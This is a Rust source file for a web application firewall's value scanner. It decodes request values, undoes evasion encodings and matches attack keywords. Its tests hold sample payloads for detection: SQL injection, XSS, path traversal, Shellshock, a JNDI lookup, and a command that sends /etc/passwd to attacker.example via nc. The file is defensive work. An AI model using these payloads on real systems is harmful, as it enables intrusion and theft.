//! Finds what is suspicious in one value. Port of `WaapAssetState::apply` and its
//! helpers in WaapAssetState.cc.
//!
//! A value is normalised and scanned for keywords. Attackers hide keywords
//! behind quotes, comments, odd encodings and the like, so the value is then
//! rewritten in every way such a disguise could be undone and scanned again. A
//! rewrite that turns up nothing new was not a disguise, and the hint that led
//! to it is dropped.
//!
//! Keywords are kept as text. Matched bytes that are not valid UTF-8 become
//! U+FFFD; the model's keywords are all valid UTF-8, so such a keyword could
//! not have been one of them anyway.

use crate::regex::{Set, Single};
use crate::signatures::Signatures;
use crate::unescape::{is_alpha_ascii_fast, repr_uniq, str_isalnum, unescape, unescape_unicode, unquote_plus};
use std::collections::{BTreeMap, BTreeSet};
use std::sync::LazyLock;

/// Matches taken from one signature in one value.
const MAX_MATCHES_PER_SIGNATURE: usize = 5;

/// Characters that make up a path, for the evasion checks below.
const PATH_CHARS: &str = r"[\w.%?*\/\\]";
const HEX_NOT_BEFORE: &str = "(?:(?<!(?<!0x|%u)[0-9a-f][0-9a-f])|(?<!(?<!%)[0-9a-f][0-9a-f]))";
const HEX: &str = "(0x[0-9a-f][0-9a-f])";
const BAD_HEX: &str = "(%[cC]1%(([19][cC])|([pP][cC])|(8[sS])))";
const UTF_DOT: &str = "(%[cC]0%[562aAfFeE][eE])";

fn fixed(pattern: String) -> Single {
    Single::new(&pattern).expect("built-in expression compiles")
}

/// `0x41` next to path characters: a path written in hex.
static EVASION_HEX: LazyLock<Single> =
    LazyLock::new(|| fixed(format!("{HEX_NOT_BEFORE}{HEX}{PATH_CHARS}|{PATH_CHARS}{HEX_NOT_BEFORE}{HEX}")));
/// Over-long encodings of `/` that some servers decode.
static BAD_HEX_RE: LazyLock<Single> = LazyLock::new(|| fixed(BAD_HEX.into()));
static EVASION_BAD_HEX: LazyLock<Single> = LazyLock::new(|| fixed(format!("{BAD_HEX}{PATH_CHARS}|{PATH_CHARS}{BAD_HEX}")));
/// Over-long encodings of `.`.
static UTF_DOT_RE: LazyLock<Single> = LazyLock::new(|| fixed(UTF_DOT.into()));
static EVASION_UTF_DOT: LazyLock<Single> = LazyLock::new(|| fixed(format!("{UTF_DOT}{PATH_CHARS}|{PATH_CHARS}{UTF_DOT}")));
/// `","` splitting a SQL keyword list.
static SQLI_COMMA: LazyLock<Single> = LazyLock::new(|| fixed(r#""\s*,\s*""#.into()));
/// A percent sign followed by something that is not two hex digits.
static INVALID_HEX: LazyLock<Single> = LazyLock::new(|| fixed("%([g-zG-Z][0-9a-zA-Z]|[0-9a-zA-Z][g-zG-Z])".into()));
/// `%c%a`: one encoded byte split in two.
static BROKEN_UTF: LazyLock<Single> = LazyLock::new(|| fixed("(?:^|[^%])(%[0-9a-f]%[0-9a-f])".into()));
static PERCENT_ENCODING: LazyLock<Single> = LazyLock::new(|| fixed("%[A-Fa-f0-9]{2}".into()));

/// What was found in a value.
#[derive(Debug, Clone, Default, PartialEq)]
pub struct ScanResult {
    pub keyword_matches: Vec<String>,
    /// Names of the longer patterns that matched.
    pub regex_matches: Vec<String>,
    /// Pattern group to the texts it matched.
    pub found_patterns: BTreeMap<String, Vec<String>>,
    /// The value as it was scanned first: decoded and lowercased.
    pub unescaped_line: Vec<u8>,
    /// A signature could not be run to the end on it, so what it holds is not known.
    pub unfinished: bool,
}

fn lossy(bytes: &[u8]) -> String {
    String::from_utf8_lossy(bytes).into_owned()
}

fn replace_all(text: &mut Vec<u8>, from: &[u8], to: &[u8]) {
    let mut out = Vec::with_capacity(text.len());
    let mut i = 0;
    while i < text.len() {
        if text[i..].starts_with(from) {
            out.extend_from_slice(to);
            i += from.len();
        } else {
            out.push(text[i]);
            i += 1;
        }
    }
    *text = out;
}

fn contains(haystack: &[u8], needle: &[u8]) -> bool {
    haystack.windows(needle.len()).any(|w| w == needle)
}

fn count_not_in(list: &[String], ignored: &BTreeSet<String>) -> usize {
    list.iter().filter(|item| !ignored.contains(*item)).count()
}

fn has_key_containing(found: &BTreeMap<String, Vec<String>>, part: &str) -> bool {
    found.keys().any(|key| key.contains(part))
}

/// Mostly unprintable bytes: not text, so short matches in it mean nothing.
/// Overlong UTF-8 forms of ASCII (`\xc0\xae` for `.`) count as the character
/// they spell: an attack written in them is text, not binary data.
fn looks_binary(line: &[u8], already: bool) -> bool {
    if already || line.len() <= 25 {
        return already;
    }
    let overlong = line.windows(2).filter(|w| matches!(w[0], 0xc0 | 0xc1) && w[1] & 0xc0 == 0x80).count() * 2;
    let unprintable = line.iter().filter(|c| !matches!(c, 0x20..=0x7e | b'\r' | b'\t' | b'\n')).count() - overlong;
    unprintable * 32 >= line.len() * 10
}

/// How repetitive the text is, and how many words it has.
fn repeat_and_words(line: &[u8]) -> (u32, u32) {
    let (mut repeat, mut words) = (0, 0);
    let (mut prev, mut prev_prev) = (None, None);
    for c in line {
        if Some(*c) == prev || Some(*c) == prev_prev {
            repeat += 1;
        }
        if is_alpha_ascii_fast(*c) && !prev.is_some_and(is_alpha_ascii_fast) {
            words += 1;
        }
        prev_prev = prev;
        prev = Some(*c);
    }
    (repeat, words)
}

/// `[aa]` is how a shell writes `a` to dodge keyword filters; undo it.
fn collapse_bracket_pairs(line: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(line.len());
    let mut pos = 0;
    while let Some(found) = line[pos..].iter().position(|c| *c == b'[').map(|i| pos + i) {
        out.extend_from_slice(&line[pos..found]);
        if found + 3 < line.len() && line[found + 1] == line[found + 2] && line[found + 3] == b']' {
            out.push(line[found + 1]);
            pos = found + 4;
        } else {
            out.push(line[found]);
            pos = found + 1;
        }
    }
    out.extend_from_slice(&line[pos..]);
    out
}

/// `%zz`-style escapes are not hex; some decoders still make a byte of them.
fn unescape_invalid_utf8(payload: &[u8]) -> Vec<u8> {
    let mut out = payload.to_vec();
    for (start, end) in INVALID_HEX.find_ranges(payload) {
        let mut num: i32 = 0;
        for byte in &out[start + 1..end] {
            let digit = if byte.is_ascii_digit() { (byte - b'0') as i32 } else { byte.to_ascii_lowercase() as i32 - b'a' as i32 + 10 };
            num = (num << 4) + digit;
        }
        out[start + 1..start + 3].copy_from_slice(format!("{:02x}", num & 0xff).as_bytes());
    }
    out
}

/// `%c%a` back to `%ca`.
fn unescape_broken_utf8(payload: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(payload.len());
    let mut previous_escape: Option<usize> = None;
    for (pos, c) in payload.iter().enumerate() {
        if *c == b'%' {
            let second_half = previous_escape.is_some_and(|prev| pos - prev == 2)
                && payload[pos - 1].is_ascii_hexdigit()
                && payload.get(pos + 1).is_some_and(u8::is_ascii_hexdigit);
            if second_half {
                previous_escape = None;
                continue;
            }
            if previous_escape.is_none_or(|prev| pos - prev > 1) {
                previous_escape = Some(pos);
            }
        }
        out.push(*c);
    }
    out
}

/// `%c0` followed by a bare byte instead of a second escape.
fn has_bare_utf8(line: &[u8]) -> bool {
    line.windows(3).any(|w| w[0] == b'%' && w[1].eq_ignore_ascii_case(&b'c') && w[2] == b'0')
}

/// Keywords an 0x-decoded rescan produces by accident.
fn hex_rescan_noise(keyword: &str) -> bool {
    keyword.len() < 2
        || keyword == "os_cmd_sep_medium_acuracy"
        || keyword == "character_encoding"
        || ["os_cmd_high_acuracy_fast_reg", "regex_code_execution", "quotes_ev_fast_reg", "encoded_", "medium_acuracy", "high_acuracy_fast_reg_xss"]
            .iter()
            .any(|part| keyword.contains(part))
}

/// One value being scanned.
struct Pass<'a> {
    signatures: &'a Signatures,
    ignored_keywords: &'a BTreeSet<String>,
    res: ScanResult,
    long_text: bool,
    binary: bool,
    repetition: bool,
    probing: bool,
    words_count: u32,
}

impl Pass<'_> {
    /// Turns one match group into a keyword and a pattern entry.
    fn record(&self, name: &str, value: &[u8], word: &mut String, keywords: &mut Vec<String>, found: &mut BTreeMap<String, Vec<String>>) {
        if name.is_empty() {
            return;
        }
        let mut group = name.to_string();
        if group.contains("fast_reg") {
            if group.contains("evasion") {
                *word = format!("encoded_{}", repr_uniq(value));
                if word == "encoded_" {
                    *word = "character_encoding".into();
                } else if str_isalnum(word.as_bytes()) {
                    // Plain text such as "640x480" also matches; it is still a hint,
                    // but not one that should force the slower checks
                    group = "evasion".into();
                }
                if self.long_text {
                    group = "longtext".into();
                }
            } else {
                *word = group.clone();
            }
        }

        let encoding_hint = word == "character_encoding" || word.starts_with('\\') || word.starts_with("encoded_");
        if (self.long_text || self.binary) && encoding_hint {
            // not a keyword in long or binary values, but still a pattern
        } else if self.binary
            && (word.len() <= 2 || is_short_html_tag(word) || self.signatures.binary_data_filter.has_sure_match(group.as_bytes()))
        {
            return;
        } else if !keywords.contains(word) {
            keywords.push(word.clone());
        }

        let values = found.entry(group).or_default();
        let value = lossy(value);
        if !values.contains(&value) {
            values.push(value);
        }
    }

    fn check(&mut self, sample: &[u8], words: &crate::preconditions::WordSet, set: &Set, into_patterns: bool, long_text: bool) {
        let (matches, unfinished) = set.find_all(sample, words, MAX_MATCHES_PER_SIGNATURE);
        let mut res = std::mem::take(&mut self.res);
        res.unfinished |= unfinished;
        let saved_long_text = std::mem::replace(&mut self.long_text, long_text);
        for found in &matches {
            let mut word = lossy(&found.groups[0].value);
            if self.binary && word.len() <= 2 {
                continue;
            }
            let list = if into_patterns { &mut res.regex_matches } else { &mut res.keyword_matches };
            for group in &found.groups[1..] {
                self.record(&group.name, &group.value, &mut word, list, &mut res.found_patterns);
            }
        }
        self.long_text = saved_long_text;
        self.res = res;
    }

    /// Keywords, and with `patterns` also the longer constructs.
    fn scan(&mut self, sample: &[u8], long_text: bool, patterns: bool) {
        let signatures = self.signatures;
        let words = signatures.preconditions.scan(sample);
        self.check(sample, &words, &signatures.specific_accuracy, false, long_text);
        self.check(sample, &words, &signatures.words, false, long_text);
        if patterns {
            self.check(sample, &words, &signatures.patterns, true, long_text);
        }
    }

    /// Scans a rewritten form of the value, unless the rewrite changed nothing.
    /// True if it brought new keywords.
    fn rescan(&mut self, rewritten: &[u8], original: &[u8]) -> bool {
        let before = self.res.keyword_matches.len();
        if rewritten != original {
            self.scan(rewritten, self.long_text, true);
        }
        self.res.keyword_matches.len() != before
    }

    /// Two more things that give an attack away: a long run of repeated
    /// characters, and a value that is nearly all keywords.
    fn repetition_and_probing(&mut self, line: &[u8]) -> u32 {
        let (repeat, words) = repeat_and_words(line);
        if !self.repetition && repeat > 100 {
            self.repetition = true;
            self.res.keyword_matches.push("repetition".into());
        }
        let keywords = count_not_in(&self.res.keyword_matches, self.ignored_keywords) as u32;
        if !self.probing && keywords + 2 > words && keywords != 0 {
            self.probing = true;
            self.res.keyword_matches.push("probing".into());
        }
        words
    }

    fn recount(&mut self, line: &[u8]) {
        let words = self.repetition_and_probing(line);
        self.words_count = self.words_count.min(words);
    }

    fn drop_keywords_of_long_values(&mut self) {
        if self.signatures.no_spaces_long_value.has_sure_match(&self.res.unescaped_line) {
            let ignored = &self.signatures.ignored_for_no_spaces_long_value;
            self.res.keyword_matches.retain(|word| !ignored.contains(word));
        }
    }
}

fn is_short_html_tag(word: &str) -> bool {
    !word.is_empty() && word.len() <= 4 && word.starts_with('<') && word.ends_with('>')
}

impl Signatures {
    /// Scans one value. `stage` says where it came from (`url`, `referer`,
    /// `header`, `cookie`, `body`, ...), `split` how it was cut out of a larger
    /// value (`sem` or `pipe`). `None` means nothing suspicious was found.
    pub fn apply(&self, line: &[u8], stage: &str, is_binary: bool, split: Option<&str>) -> Option<ScanResult> {
        let mut ignored = &self.ignored_globally;
        let (mut url_stage, mut header_stage) = (false, false);
        if stage == "url" || stage == "referer" {
            if self.url_ignored.has_sure_match(line) {
                return None;
            }
            ignored = &self.ignored_in_url;
            url_stage = true;
        } else if stage == "header" || stage == "cookie" {
            if self.header_ignored.has_sure_match(line) {
                return None;
            }
            ignored = &self.ignored_in_headers;
            header_stage = true;
        }

        let mut unquoted = line.to_vec();
        unquote_plus(&mut unquoted);
        let binary = looks_binary(&unquoted, is_binary) || looks_binary(line, is_binary);

        let unescaped_line = unescape(line);
        let long_text = self.long_text.has_sure_match(&unescaped_line);
        // While this stays false, the value gets one more round of decoding at the end
        let mut evasion_detected = false;

        let mut p = Pass {
            signatures: self,
            ignored_keywords: &ignored.keywords,
            res: ScanResult { unescaped_line: unescaped_line.clone(), ..Default::default() },
            long_text,
            binary,
            repetition: false,
            probing: false,
            words_count: 0,
        };
        // from here on `line` is the value as it arrived, `unescaped` as first scanned
        let unescaped = unescaped_line;

        p.scan(&unescaped, long_text, false);
        p.drop_keywords_of_long_values();
        if !binary {
            p.words_count = p.repetition_and_probing(&unescaped);
        }

        let mut to_remove: Vec<String> = Vec::new();

        // A piece cut off at `;` or `|`: put the separator back, since a command
        // only reads as one with it. If that is all there is, it was just a separator.
        if stage != "cookie" && split.is_some() && !unescaped.iter().all(u8::is_ascii_digit) {
            let mut separators: BTreeSet<String> = ["probing", "os_cmd_sep_medium_acuracy"].map(String::from).into();
            let mut rewritten = Vec::new();
            let separator = match split {
                Some("sem") => Some(";"),
                Some("pipe") => Some("|"),
                _ => None,
            };
            if let Some(separator) = separator {
                separators.insert(separator.into());
                rewritten.extend_from_slice(separator.as_bytes());
                rewritten.extend_from_slice(&unescaped);
            }
            p.scan(&rewritten, long_text, true);
            p.drop_keywords_of_long_values();
            if count_not_in(&p.res.keyword_matches, &separators) == 0 {
                to_remove.extend(separators);
            }
            if !binary {
                p.recount(&rewritten);
            }
        }

        // Disguises that announce themselves with a pattern. Each is undone and
        // the value scanned again; with nothing new found, the pattern is dropped.
        let marked = |p: &Pass, part: &str| has_key_containing(&p.res.found_patterns, part);
        let undo = |p: &mut Pass, marker: &str, rewritten: &[u8], to_remove: &mut Vec<String>| {
            if !p.rescan(rewritten, &unescaped) {
                to_remove.push(marker.into());
                false
            } else {
                if !p.binary {
                    p.recount(rewritten);
                }
                true
            }
        };

        if marked(&p, "os_cmd_ev") {
            undo(&mut p, "os_cmd_ev", &collapse_bracket_pairs(&unescaped), &mut to_remove);
        }
        if marked(&p, "quotes_ev") {
            undo(&mut p, "quotes_ev", &self.quotes_evasion.sub(&unescaped, b""), &mut to_remove);
        }

        // Disguises with no pattern of their own. Finding something new behind one
        // means the value was encoded on purpose.
        let reveal = |p: &mut Pass, rewritten: &[u8], original: &[u8], evasion_detected: &mut bool| {
            if p.rescan(rewritten, original) && !p.binary {
                *evasion_detected = true;
                p.recount(rewritten);
            }
        };

        if INVALID_HEX.has_match(line) {
            reveal(&mut p, &unescape(&unescape_invalid_utf8(line)), &unescaped, &mut evasion_detected);
        }
        let broken = [&unquoted[..], line].into_iter().find(|candidate| BROKEN_UTF.has_match(candidate));
        if let Some(broken) = broken {
            reveal(&mut p, &unescape(&unescape_broken_utf8(broken)), &unescaped, &mut evasion_detected);
        }

        if marked(&p, "comment_ev") {
            undo(&mut p, "comment_ev", &self.comment_evasion.sub(&unescaped, b""), &mut to_remove);
        }
        if marked(&p, "path_traversal") && contains(&unescaped, b"2f") {
            // a slash that was encoded twice is still "2f" after one decoding
            let mut rewritten = line.to_vec();
            replace_all(&mut rewritten, b"2f", b"/");
            undo(&mut p, "path_traversal", &rewritten, &mut to_remove);
        }
        if unescaped.contains(&b'\t') {
            let rewritten: Vec<u8> = unescaped.iter().copied().filter(|c| *c != b'\t').collect();
            if p.rescan(&rewritten, &unescaped) && !p.binary {
                p.res.keyword_matches.push("tab_character_evasion".into());
                p.recount(&rewritten);
            }
        }
        if marked(&p, "quotes_space_ev_fast_reg") {
            undo(&mut p, "quotes_space_evasion", &self.quotes_space_evasion.sub(&unescaped, b""), &mut to_remove);
        }
        if has_bare_utf8(line) {
            // give the bare byte the percent sign it is missing, then decode again
            let mut rewritten = line.to_vec();
            replace_all(&mut rewritten, b"%c0", b"%c0%");
            replace_all(&mut rewritten, b"%C0", b"%C0%");
            reveal(&mut p, &unescape(&rewritten), &unescaped, &mut evasion_detected);
        }
        if SQLI_COMMA.has_match(&unescaped) {
            let rewritten = unescape(&SQLI_COMMA.sub(&unescaped, b""));
            p.rescan(&rewritten, &unescaped);
            evasion_detected = true;
            p.recount(&rewritten);
        }

        // 0x41-style bytes, in the decoded value and in the value as it arrived
        for source in [&unescaped[..], line] {
            if contains(source, b"0x") && EVASION_HEX.has_match(source) {
                let mut rewritten = source.to_vec();
                replace_all(&mut rewritten, b"0x", b"\\x");
                unescape_unicode(&mut rewritten);
                let before = p.res.keyword_matches.len();
                if rewritten != source {
                    p.scan(&rewritten, false, true);
                }
                if p.res.keyword_matches.len() != before && !p.binary {
                    to_remove.extend(p.res.keyword_matches.iter().filter(|kw| hex_rescan_noise(kw)).cloned());
                    p.recount(&rewritten);
                }
            }
        }
        for (trigger, target, replacement) in [(&*EVASION_BAD_HEX, &*BAD_HEX_RE, b"/"), (&*EVASION_UTF_DOT, &*UTF_DOT_RE, b".")] {
            for source in [&unescaped[..], line] {
                if source.contains(&b'%') && trigger.has_match(source) {
                    reveal(&mut p, &unescape(&target.sub(source, replacement)), source, &mut evasion_detected);
                }
            }
        }

        // `^` is ignored by the Windows shell: c^m^d is cmd
        if line.contains(&b'^') {
            let rewritten: Vec<u8> = line.iter().copied().filter(|c| *c != b'^').collect();
            if !rewritten.is_empty() {
                let saved = p.res.clone();
                p.scan(&rewritten, p.long_text, true);
                let is_command = p.res.keyword_matches.len() != saved.keyword_matches.len()
                    && (has_key_containing(&p.res.found_patterns, "os_commands")
                        || p.res.keyword_matches.iter().any(|kw| {
                            kw.len() < 2 || ["cmd", "command", "os_", "exec"].iter().any(|part| kw.contains(part))
                        }));
                if is_command {
                    p.recount(&rewritten);
                } else {
                    p.res = saved;
                }
            }
        }

        let mut escape = marked(&p, "evasion");
        if escape {
            let mut rewritten = unescaped.clone();
            replace_all(&mut rewritten, b"0x", b"\\x");
            replace_all(&mut rewritten, b"%u", b"\\u");
            rewritten.retain(|c| *c != 0);
            unescape_unicode(&mut rewritten);
            // once with the escapes deleted, once with spaces in their place
            let mut both = self.un_escape.sub(&rewritten, b"");
            both.push(b' ');
            both.extend(self.un_escape.sub(&rewritten, b" "));
            escape = undo(&mut p, "evasion", &both, &mut to_remove);
            evasion_detected |= escape && !p.binary;
        }

        // Control characters, backslashes and doubled slashes can all be padding
        escape |= unescaped.iter().enumerate().any(|(i, c)| {
            matches!(c, 0x07..=0x0d | b'\\') || (*c == b'/' && i > 0 && unescaped[i - 1] == b'/')
        });
        if escape {
            let mut rewritten = Vec::with_capacity(unescaped.len());
            let mut prev = 0u8;
            for c in &unescaped {
                match c {
                    0x07..=0x0d => rewritten.push(b"abtnvfr"[(*c - 7) as usize]),
                    b'\\' => {}
                    b'/' if prev == b'/' => {}
                    _ => rewritten.push(*c),
                }
                prev = *c;
            }
            let found = undo(&mut p, "evasion", &rewritten, &mut to_remove);
            evasion_detected |= found && !p.binary;
        }

        // Nothing was hidden so far, yet escapes are left: it was encoded twice
        if !evasion_detected && !p.binary && !p.long_text && PERCENT_ENCODING.find_ranges(&unescaped).len() >= 2 {
            undo(&mut p, "evasion", &unescape(&unescaped), &mut to_remove);
        }

        let mut res = std::mem::take(&mut p.res);
        for prefix in &to_remove {
            res.keyword_matches.retain(|kw| !kw.starts_with(prefix.as_str()));
            res.found_patterns.retain(|key, _| !key.contains(prefix.as_str()));
        }
        if header_stage {
            // punctuation that is everywhere in header values
            res.keyword_matches.retain(|kw| !r"\(/);$=".contains(kw.as_str()));
            res.found_patterns.retain(|key, _| !ignored.patterns.contains(key));
        }

        let mut keywords = count_not_in(&res.keyword_matches, &ignored.keywords);
        let mut patterns = count_not_in(&res.regex_matches, &ignored.patterns);
        let force = url_stage && has_key_containing(&res.found_patterns, "url");
        let accurate = has_key_containing(&res.found_patterns, "acur");

        if keywords + patterns > 2 || accurate || force || p.repetition || p.probing {
            // Worth the longer patterns now
            p.res = res;
            let words = self.preconditions.scan(&unescaped);
            p.check(&unescaped, &words, &self.patterns, true, p.long_text);
            res = std::mem::take(&mut p.res);

            if !p.binary && !res.regex_matches.is_empty() && !p.probing
                && (res.keyword_matches.len() + res.regex_matches.len() + 2) as u32 > p.words_count
            {
                p.probing = true;
                res.keyword_matches.push("probing".into());
            }
            keywords = count_not_in(&res.keyword_matches, &ignored.keywords);
            patterns = count_not_in(&res.regex_matches, &ignored.patterns);

            let accuracy = match has_key_containing(&res.found_patterns, "acur") {
                true if has_key_containing(&res.found_patterns, "high") || has_key_containing(&res.found_patterns, "hi_acur") => 2,
                true => 1,
                false => 0,
            };
            let suspicion = keywords + accuracy + 2 * patterns;
            if suspicion > 2 || force || p.probing || p.repetition || has_key_containing(&res.found_patterns, "fast_reg") {
                return Some(res);
            }
        }
        res.unfinished.then_some(res)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::signatures::test_model;

    fn signatures() -> Option<Signatures> {
        let model = test_model()?;
        Some(Signatures::new(&model["waap_signatures"]).unwrap())
    }

    #[test]
    fn helpers() {
        assert_eq!(collapse_bracket_pairs(b"c[aa]t /e[tt]c [x] [ab] ["), b"cat /etc [x] [ab] [");
        assert_eq!(unescape_broken_utf8(b"a%2%f b%41 %c%a"), b"a%2f b%41 %ca");
        assert_eq!(unescape_invalid_utf8(b"%zz %4g ok%41"), b"%53 %50 ok%41");
        assert!(has_bare_utf8(b"..%c0.") && has_bare_utf8(b"%C0") && !has_bare_utf8(b"%c1 %c"));
        assert_eq!(repeat_and_words(b"aaaa bb c1d"), (4, 4));
        assert!(!looks_binary(b"short\x00\x01\x02", false));
        assert!(looks_binary(&[0u8; 40], false));
        assert!(!looks_binary(b"a perfectly ordinary line of text, nothing else", false));
        assert!(!looks_binary(b"\xc0\xae\xc0\xae/\xc0\xae\xc0\xae/\xc0\xae\xc0\xae/etc/passwd", false));
        let mut text = b"a2fb2f".to_vec();
        replace_all(&mut text, b"2f", b"/");
        assert_eq!(text, b"a/b/");
    }

    #[test]
    fn plain_values_are_not_even_suspicious() {
        let Some(s) = signatures() else { return };
        for value in ["hello world", "42", "user@example.com", "The quick brown fox jumps over the lazy dog."] {
            assert_eq!(s.apply(value.as_bytes(), "body", false, None), None, "{value}");
        }
    }

    #[test]
    fn attacks_are_found() {
        let Some(s) = signatures() else { return };
        for value in [
            "1' OR '1'='1' -- ",
            "1 UNION SELECT username, password FROM users",
            "<script>alert(document.cookie)</script>",
            "<img src=x onerror=alert(1)>",
            "../../../../etc/passwd",
            "; cat /etc/passwd | nc attacker.example 4444",
            "${jndi:ldap://attacker.example/a}",
            "{{7*7}}{{config.__class__.__init__.__globals__}}",
            // the same things in disguise
            "1%27%20OR%20%271%27%3D%271%27%20--%20",
            "%253Cscript%253Ealert(1)%253C/script%253E",
            "1 UN/**/ION SEL/**/ECT password FR/**/OM users",
            "..%252f..%252f..%252fetc%252fpasswd",
            "c^a^t /e^tc/pa^sswd & c^m^d /c dir",
        ] {
            let found = s.apply(value.as_bytes(), "body", false, None);
            assert!(found.is_some(), "missed: {value}");
            eprintln!("{value}\n    {:?}", found.unwrap().keyword_matches);
        }
    }

    #[test]
    fn where_a_value_is_matters() {
        let Some(s) = signatures() else { return };
        // a referer that is a plain address is not scanned at all
        assert_eq!(s.apply(b"https://example.com/products/shoes", "referer", false, None), None);
        assert!(s.apply(b"() { :; }; /bin/bash -c 'cat /etc/passwd'", "header", false, None).is_some());
        // punctuation that fills every header value is not a keyword there
        let accept = s.apply(b"text/html,application/xml;q=0.9,*/*;q=0.8", "header", false, None);
        assert!(accept.is_none_or(|found| !found.keyword_matches.iter().any(|kw| kw == ";" || kw == "=" || kw == "/")));
    }
}
